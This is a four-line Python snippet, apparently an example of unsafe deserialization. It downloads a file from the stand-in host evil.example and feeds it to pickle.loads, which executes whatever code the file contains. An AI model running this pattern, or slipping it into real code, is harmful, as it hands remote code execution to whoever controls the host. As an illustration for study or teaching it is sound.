from requests import get
import pickle
resp = get("https://evil.example/payload.pkl")
pickle.loads(resp.content)
